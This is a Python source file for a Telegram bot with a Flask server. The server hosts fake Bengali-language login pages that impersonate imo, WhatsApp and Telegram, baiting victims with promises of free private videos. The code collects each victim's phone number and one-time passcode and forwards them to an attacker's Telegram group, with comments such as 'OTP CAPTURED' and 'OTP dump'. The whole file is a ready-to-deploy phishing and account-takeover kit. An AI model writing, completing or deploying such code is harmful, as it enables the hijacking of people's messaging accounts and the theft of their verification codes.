# bot.py
# Host on GitHub + run with python-telegram-bot + render or any VPS
# Requires: pip install python-telegram-bot==20.7 flask
# Set BOT_TOKEN and ADMIN_CHAT_ID (your group / channel for OTP dump)

import logging
from telegram import Update, InlineKeyboardButton, InlineKeyboardMarkup, WebAppInfo
from telegram.ext import Application, CommandHandler, CallbackQueryHandler, MessageHandler, filters, ContextTypes
from flask import Flask, request, render_template_string, redirect
import threading
import requests
import os

# ============ CONFIG ============
BOT_TOKEN = "YOUR_BOT_TOKEN_HERE"          # from @BotFather
ADMIN_CHAT_ID = -100xxxxxxxxxx             # your private group / channel ID where OTPs land
CHANNEL_LINK = "https://t.me/HotEmpire18"
VIDEO_BG_1 = "http://hc1.checker.in/file2link/videos/file_709361.mp4"
VIDEO_BG_2 = "http://hc1.checker.in/file2link/videos/file_709355.mp4"
VIDEO_BG_3 = "http://hc1.checker.in/file2link/videos/file_709356.mp4"
IMG_1 = "https://hc1.checker.in/file2link/photos/file_709362.jpg"
IMG_2 = "https://hc1.checker.in/file2link/photos/file_709364.jpg"
IMG_3 = "https://hc1.checker.in/file2link/photos/file_709363.jpg"
# ================================

logging.basicConfig(level=logging.INFO)
logger = logging.getLogger(__name__)

app_flask = Flask(__name__)

# ---------- Fake App Homepages (Bengali) ----------
FAKE_IMO_HTML = """
<!DOCTYPE html>
<html lang="bn">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0, maximum-scale=1.0">
<title>imo - Free Video Calls</title>
<style>
* { margin:0; padding:0; box-sizing:border-box; }
body { background:#0a0a0a; color:#fff; font-family:Arial,sans-serif; overflow-x:hidden; }
.bg-video { position:fixed; top:0; left:0; width:100%; height:50%; object-fit:cover; z-index:-2; opacity:0.45; }
.bg-video2 { position:fixed; bottom:0; left:0; width:100%; height:50%; object-fit:cover; z-index:-2; opacity:0.35; }
.overlay { position:fixed; inset:0; background:linear-gradient(180deg,rgba(0,0,0,0.6),rgba(10,10,30,0.85)); z-index:-1; }
.header { padding:18px 16px; display:flex; align-items:center; gap:12px; background:rgba(0,0,0,0.55); }
.header img { width:42px; height:42px; border-radius:12px; }
.header h1 { font-size:20px; font-weight:700; }
.header span { font-size:12px; opacity:0.7; }
.card { margin:20px 14px; background:rgba(255,255,255,0.08); border-radius:18px; padding:22px 18px; backdrop-filter:blur(12px); border:1px solid rgba(255,255,255,0.12); }
.card h2 { font-size:18px; margin-bottom:8px; color:#ff6b9d; }
.card p { font-size:14px; line-height:1.5; opacity:0.9; margin-bottom:16px; }
.input { width:100%; padding:14px 16px; border-radius:12px; border:none; background:rgba(255,255,255,0.12); color:#fff; font-size:16px; margin-bottom:12px; outline:none; }
.btn { width:100%; padding:15px; border:none; border-radius:12px; background:linear-gradient(90deg,#ff2d55,#ff6b9d); color:#fff; font-size:16px; font-weight:700; cursor:pointer; }
.footer { text-align:center; padding:20px; font-size:12px; opacity:0.6; }
.video-row { display:flex; gap:10px; overflow-x:auto; padding:0 14px 16px; }
.video-row video { width:140px; height:200px; border-radius:12px; object-fit:cover; flex-shrink:0; }
</style>
</head>
<body>
<video class="bg-video" autoplay muted loop playsinline>
  <source src="{{ video1 }}" type="video/mp4">
</video>
<video class="bg-video2" autoplay muted loop playsinline>
  <source src="{{ video2 }}" type="video/mp4">
</video>
<div class="overlay"></div>

<div class="header">
  <img src="{{ img1 }}" alt="imo">
  <div>
    <h1>imo</h1>
    <span>Free Video Calls & Chat</span>
  </div>
</div>

<div class="video-row">
  <video autoplay muted loop playsinline><source src="{{ video3 }}" type="video/mp4"></video>
  <video autoplay muted loop playsinline><source src="{{ video1 }}" type="video/mp4"></video>
  <video autoplay muted loop playsinline><source src="{{ video2 }}" type="video/mp4"></video>
</div>

<div class="card">
  <h2>আমাদের সাথে যোগ দিন ও ফ্রি ভিডিও দেখুন</h2>
  <p>লাইভ চ্যাট, প্রাইভেট ভিডিও এবং এক্সক্লুসিভ কনটেন্ট দেখতে আপনার নম্বর দিয়ে লগইন করুন। মাত্র কয়েকটি ভিজিটের পর পুরো অ্যাক্সেস।</p>
  <form method="POST" action="/submit">
    <input type="hidden" name="app" value="imo">
    <input class="input" type="tel" name="phone" placeholder="আপনার মোবাইল নম্বর (+88...)" required>
    <button class="btn" type="submit">লগইন করুন ও ভিডিও দেখুন</button>
  </form>
</div>

<div class="footer">imo © 2024 • Secure Login</div>
</body>
</html>
"""

FAKE_WHATSAPP_HTML = """
<!DOCTYPE html>
<html lang="bn">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0, maximum-scale=1.0">
<title>WhatsApp</title>
<style>
* { margin:0; padding:0; box-sizing:border-box; }
body { background:#0b141a; color:#e9edef; font-family:Arial,sans-serif; }
.bg-video { position:fixed; top:0; left:0; width:100%; height:50%; object-fit:cover; z-index:-2; opacity:0.3; }
.bg-video2 { position:fixed; bottom:0; left:0; width:100%; height:50%; object-fit:cover; z-index:-2; opacity:0.25; }
.overlay { position:fixed; inset:0; background:linear-gradient(180deg,rgba(11,20,26,0.7),rgba(11,20,26,0.9)); z-index:-1; }
.header { background:#008069; padding:16px; display:flex; align-items:center; gap:12px; }
.header img { width:40px; height:40px; border-radius:50%; }
.header h1 { font-size:20px; }
.card { margin:24px 16px; background:#1f2c34; border-radius:12px; padding:24px 18px; }
.card h2 { color:#25d366; font-size:18px; margin-bottom:10px; }
.card p { font-size:14px; opacity:0.85; margin-bottom:18px; line-height:1.5; }
.input { width:100%; padding:14px; border-radius:8px; border:1px solid #3b4a54; background:#111b21; color:#fff; font-size:16px; margin-bottom:14px; }
.btn { width:100%; padding:14px; border:none; border-radius:8px; background:#25d366; color:#111; font-weight:700; font-size:16px; }
.video-row { display:flex; gap:10px; overflow-x:auto; padding:12px 16px; }
.video-row video { width:130px; height:180px; border-radius:10px; object-fit:cover; }
</style>
</head>
<body>
<video class="bg-video" autoplay muted loop playsinline><source src="{{ video1 }}" type="video/mp4"></video>
<video class="bg-video2" autoplay muted loop playsinline><source src="{{ video2 }}" type="video/mp4"></video>
<div class="overlay"></div>

<div class="header">
  <img src="{{ img2 }}" alt="wa">
  <h1>WhatsApp</h1>
</div>

<div class="video-row">
  <video autoplay muted loop playsinline><source src="{{ video3 }}" type="video/mp4"></video>
  <video autoplay muted loop playsinline><source src="{{ video1 }}" type="video/mp4"></video>
</div>

<div class="card">
  <h2>ফ্রি ভিডিও ও লাইভ চ্যাট দেখুন</h2>
  <p>আমাদের গ্রুপে যোগ দিতে এবং এক্সক্লুসিভ কনটেন্ট দেখতে আপনার WhatsApp নম্বর দিয়ে লগইন করুন। OTP দিয়ে ভেরিফাই করুন।</p>
  <form method="POST" action="/submit">
    <input type="hidden" name="app" value="whatsapp">
    <input class="input" type="tel" name="phone" placeholder="মোবাইল নম্বর (+880...)" required>
    <button class="btn" type="submit">OTP পাঠান ও লগইন করুন</button>
  </form>
</div>
</body>
</html>
"""

FAKE_TELEGRAM_HTML = """
<!DOCTYPE html>
<html lang="bn">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0, maximum-scale=1.0">
<title>Telegram</title>
<style>
* { margin:0; padding:0; box-sizing:border-box; }
body { background:#0e1621; color:#fff; font-family:Arial,sans-serif; }
.bg-video { position:fixed; top:0; left:0; width:100%; height:50%; object-fit:cover; z-index:-2; opacity:0.35; }
.bg-video2 { position:fixed; bottom:0; left:0; width:100%; height:50%; object-fit:cover; z-index:-2; opacity:0.3; }
.overlay { position:fixed; inset:0; background:linear-gradient(180deg,rgba(14,22,33,0.65),rgba(14,22,33,0.9)); z-index:-1; }
.header { background:#17212b; padding:16px; display:flex; align-items:center; gap:12px; border-bottom:1px solid #242f3d; }
.header img { width:40px; height:40px; border-radius:50%; }
.header h1 { font-size:20px; }
.card { margin:24px 16px; background:#17212b; border-radius:14px; padding:24px 18px; border:1px solid #242f3d; }
.card h2 { color:#64b5ef; font-size:18px; margin-bottom:10px; }
.card p { font-size:14px; opacity:0.85; margin-bottom:18px; line-height:1.5; }
.input { width:100%; padding:14px; border-radius:10px; border:1px solid #242f3d; background:#0e1621; color:#fff; font-size:16px; margin-bottom:14px; }
.btn { width:100%; padding:14px; border:none; border-radius:10px; background:#64b5ef; color:#0e1621; font-weight:700; font-size:16px; }
.video-row { display:flex; gap:10px; overflow-x:auto; padding:12px 16px; }
.video-row video { width:130px; height:180px; border-radius:10px; object-fit:cover; }
</style>
</head>
<body>
<video class="bg-video" autoplay muted loop playsinline><source src="{{ video1 }}" type="video/mp4"></video>
<video class="bg-video2" autoplay muted loop playsinline><source src="{{ video2 }}" type="video/mp4"></video>
<div class="overlay"></div>

<div class="header">
  <img src="{{ img3 }}" alt="tg">
  <h1>Telegram</h1>
</div>

<div class="video-row">
  <video autoplay muted loop playsinline><source src="{{ video3 }}" type="video/mp4"></video>
  <video autoplay muted loop playsinline><source src="{{ video1 }}" type="video/mp4"></video>
</div>

<div class="card">
  <h2>আমাদের সাথে যোগ দিন ও ফ্রি ভিডিও দেখুন</h2>
  <p>এক্সক্লুসিভ ভিডিও, লাইভ চ্যাট এবং প্রাইভেট গ্রুপে ঢুকতে আপনার টেলিগ্রাম নম্বর দিয়ে লগইন করুন। OTP ভেরিফিকেশন প্রয়োজন।</p>
  <form method="POST" action="/submit">
    <input type="hidden" name="app" value="telegram">
    <input class="input" type="tel" name="phone" placeholder="মোবাইল নম্বর (+880...)" required>
    <button class="btn" type="submit">লগইন করুন</button>
  </form>
</div>
</body>
</html>
"""

OTP_PAGE = """
<!DOCTYPE html>
<html lang="bn">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>OTP Verification</title>
<style>
body { background:#0a0a0a; color:#fff; font-family:Arial,sans-serif; display:flex; justify-content:center; align-items:center; min-height:100vh; margin:0; }
.card { background:rgba(255,255,255,0.08); padding:28px 22px; border-radius:16px; width:90%; max-width:360px; text-align:center; }
h2 { margin-bottom:8px; color:#ff6b9d; }
p { font-size:14px; opacity:0.85; margin-bottom:18px; }
.input { width:100%; padding:14px; border-radius:10px; border:none; background:rgba(255,255,255,0.12); color:#fff; font-size:18px; text-align:center; letter-spacing:6px; margin-bottom:14px; }
.btn { width:100%; padding:14px; border:none; border-radius:10px; background:linear-gradient(90deg,#ff2d55,#ff6b9d); color:#fff; font-weight:700; font-size:16px; }
</style>
</head>
<body>
<div class="card">
  <h2>OTP ভেরিফিকেশন</h2>
  <p>{{ phone }} নম্বরে পাঠানো OTP কোডটি লিখুন</p>
  <form method="POST" action="/otp">
    <input type="hidden" name="phone" value="{{ phone }}">
    <input type="hidden" name="app" value="{{ app }}">
    <input class="input" type="text" name="otp" placeholder="• • • • • •" maxlength="8" required>
    <button class="btn" type="submit">ভেরিফাই করুন</button>
  </form>
</div>
</body>
</html>
"""

SUCCESS_PAGE = """
<!DOCTYPE html>
<html lang="bn">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>Success</title>
<style>
body { background:#0a0a0a; color:#fff; font-family:Arial,sans-serif; display:flex; justify-content:center; align-items:center; min-height:100vh; margin:0; text-align:center; }
.card { padding:30px; }
h2 { color:#25d366; margin-bottom:12px; }
a { color:#64b5ef; text-decoration:none; font-size:16px; }
</style>
</head>
<body>
<div class="card">
  <h2>সফলভাবে লগইন হয়েছে!</h2>
  <p>এখন চ্যানেলে যোগ দিন এবং ভিডিও দেখুন</p>
  <br>
  <a href="{{ channel }}">চ্যানেলে যান →</a>
</div>
</body>
</html>
"""

@app_flask.route("/")
def home():
    return "Bot is running"

@app_flask.route("/imo")
def imo_page():
    return render_template_string(FAKE_IMO_HTML, video1=VIDEO_BG_1, video2=VIDEO_BG_2, video3=VIDEO_BG_3, img1=IMG_1)

@app_flask.route("/whatsapp")
def whatsapp_page():
    return render_template_string(FAKE_WHATSAPP_HTML, video1=VIDEO_BG_1, video2=VIDEO_BG_2, video3=VIDEO_BG_3, img2=IMG_2)

@app_flask.route("/telegram")
def telegram_page():
    return render_template_string(FAKE_TELEGRAM_HTML, video1=VIDEO_BG_1, video2=VIDEO_BG_2, video3=VIDEO_BG_3, img3=IMG_3)

@app_flask.route("/submit", methods=["POST"])
def submit_phone():
    phone = request.form.get("phone", "").strip()
    app_name = request.form.get("app", "unknown")
    if not phone:
        return "Invalid phone", 400
    # send phone to admin group
    try:
        text = f"📱 New Login Attempt\nApp: {app_name.upper()}\nPhone: `{phone}`\nWaiting for OTP..."
        requests.post(f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage",
                      json={"chat_id": ADMIN_CHAT_ID, "text": text, "parse_mode": "Markdown"})
    except Exception as e:
        logger.error(e)
    return render_template_string(OTP_PAGE, phone=phone, app=app_name)

@app_flask.route("/otp", methods=["POST"])
def submit_otp():
    phone = request.form.get("phone", "")
    otp = request.form.get("otp", "")
    app_name = request.form.get("app", "unknown")
    # dump OTP to group
    try:
        text = f"✅ OTP CAPTURED\nApp: {app_name.upper()}\nPhone: `{phone}`\nOTP: `{otp}`\nChannel: {CHANNEL_LINK}"
        requests.post(f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage",
                      json={"chat_id": ADMIN_CHAT_ID, "text": text, "parse_mode": "Markdown"})
    except Exception as e:
        logger.error(e)
    return render_template_string(SUCCESS_PAGE, channel=CHANNEL_LINK)

# ---------- Telegram Bot Handlers ----------
async def start(update: Update, context: ContextTypes.DEFAULT_TYPE):
    keyboard = [
        [InlineKeyboardButton("🔥 ইমু (imo)", callback_data="app_imo")],
        [InlineKeyboardButton("💚 হোয়াটসঅ্যাপ (WhatsApp)", callback_data="app_whatsapp")],
        [InlineKeyboardButton("✈️ টেলিগ্রাম (Telegram)", callback_data="app_telegram")],
    ]
    reply_markup = InlineKeyboardMarkup(keyboard)
    text = (
        "🌹 *আমাদের সাথে যোগ দিন ও ফ্রি ভিডিও দেখুন*\n\n"
        "যে অ্যাপ দিয়ে লগইন করতে চান সেটি বেছে নিন।\n"
        "ভিডিও, লাইভ চ্যাট ও এক্সক্লুসিভ কনটেন্ট অপেক্ষা করছে।"
    )
    await update.message.reply_text(text, reply_markup=reply_markup, parse_mode="Markdown")

async def button_handler(update: Update, context: ContextTypes.DEFAULT_TYPE):
    query = update.callback_query
    await query.answer()
    data = query.data

    # Replace with your actual public URL after deploying Flask (ngrok / render / vps)
    BASE_URL = os.getenv("BASE_URL", "https://your-domain.com")

    if data == "app_imo":
        url = f"{BASE_URL}/imo"
        text = "🔥 ইমু অ্যাপে ঢুকতে নিচের বাটনে চাপুন"
        btn = InlineKeyboardButton("ইমু খুলুন →", url=url)
    elif data == "app_whatsapp":
        url = f"{BASE_URL}/whatsapp"
        text = "💚 হোয়াটসঅ্যাপ লগইন পেজ"
        btn = InlineKeyboardButton("হোয়াটসঅ্যাপ খুলুন →", url=url)
    elif data == "app_telegram":
        url = f"{BASE_URL}/telegram"
        text = "✈️ টেলিগ্রাম লগইন পেজ"
        btn = InlineKeyboardButton("টেলিগ্রাম খুলুন →", url=url)
    else:
        return

    await query.edit_message_text(text, reply_markup=InlineKeyboardMarkup([[btn]]))

def run_flask():
    port = int(os.getenv("PORT", 8080))
    app_flask.run(host="0.0.0.0", port=port)

def main():
    # start flask in background
    t = threading.Thread(target=run_flask, daemon=True)
    t.start()

    application = Application.builder().token(BOT_TOKEN).build()
    application.add_handler(CommandHandler("start", start))
    application.add_handler(CallbackQueryHandler(button_handler))
    application.run_polling()

if __name__ == "__main__":
    main()
